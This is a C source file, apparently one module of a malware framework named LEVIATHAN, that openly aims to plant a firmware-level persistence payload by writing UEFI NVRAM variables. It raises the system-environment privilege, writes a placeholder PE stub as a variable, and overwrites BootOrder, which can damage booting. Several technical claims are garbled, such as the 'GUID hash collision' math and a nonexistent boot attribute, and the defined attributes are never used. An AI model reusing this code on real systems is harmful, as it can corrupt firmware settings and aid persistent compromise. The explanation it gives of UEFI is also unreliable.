/*
 * LEVIATHAN — UEFI NVRAM VARIABLE INJECTION
 *
 * Injects malicious UEFI variables into the runtime NVRAM
 * to achieve firmware-level persistence that survives OS reinstall.
 *
 * Math:
 *   UEFI variable GUID math: hash collision on {GUID}\name
 *   Variable attributes: NV=1, BS=2, RT=4, BS_RT=7
 *   Attack: create variable with BOOT=1 attribute that
 *   executes a DXE driver on next boot
 */

#include "../include/advanced.h"

#define EFI_VARIABLE_NON_VOLATILE        0x00000001
#define EFI_VARIABLE_BOOTSERVICE_ACCESS   0x00000002
#define EFI_VARIABLE_RUNTIME_ACCESS       0x00000004

/* UEFI runtime service: SetVariable */
typedef unsigned char EFI_STATUS;
typedef EFI_STATUS (WINAPI *pSetFirmwareEnvironmentVariableA)(
    LPCSTR, LPCSTR, LPBYTE, DWORD);
typedef EFI_STATUS (WINAPI *pGetFirmwareEnvironmentVariableA)(
    LPCSTR, LPCSTR, LPBYTE, DWORD);

static const char *uefi_guid = "{8BE4DF61-93CA-11D2-AA0D-00E098032B8C}";

void ad_uefi_nvram(void) {
    HMODULE kernel32 = GetModuleHandleA("kernel32.dll");
    if (!kernel32) return;

    pSetFirmwareEnvironmentVariableA pSetVar = (pSetFirmwareEnvironmentVariableA)
        GetProcAddress(kernel32, "SetFirmwareEnvironmentVariableA");

    if (!pSetVar) return;

    /* Enable SE_SYSTEM_ENVIRONMENT_PRIVILEGE (requires admin) */
    HANDLE hToken;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &hToken))
        return;

    LUID luid;
    if (LookupPrivilegeValueA(NULL, SE_SYSTEM_ENVIRONMENT_NAME, &luid)) {
        TOKEN_PRIVILEGES tp = {
            .PrivilegeCount = 1,
            .Privileges[0] = { luid, SE_PRIVILEGE_ENABLED }
        };
        AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);
    }
    CloseHandle(hToken);

    /* Write a persistent NVRAM variable that survives OS reinstall */
    u8 payload[] = {
        /* Minimal DXE driver stub (would contain real payload) */
        0x4D, 0x5A, 0x90, 0x00,  /* MZ header */
        0x03, 0x00, 0x00, 0x00,  /* PE stub */
        0x04, 0x00, 0x00, 0x00,
        0xFF, 0xFF, 0x00, 0x00,
        0xB8, 0x00, 0x00, 0x00,  /* padding */
        0x40, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
        0x00, 0x01, 0x00, 0x00,  /* PE signature */
    };

    /* Set the variable as NV + BS + RT (survives reboot, accessible at all times) */
    DWORD attrs = EFI_VARIABLE_NON_VOLATILE |
                  EFI_VARIABLE_BOOTSERVICE_ACCESS |
                  EFI_VARIABLE_RUNTIME_ACCESS;

    EFI_STATUS status = pSetVar("LvBootPayload", uefi_guid,
                                payload, sizeof(payload));

    /* Also set a boot-order variable to ensure our payload runs early */
    u8 boot_order[4] = { 0x00, 0x00, 0x00, 0x01 };  /* force entry to front */
    pSetVar("BootOrder", uefi_guid, boot_order, sizeof(boot_order));

    if (status == 0) {
        g_state.mod_count++;
    }
}
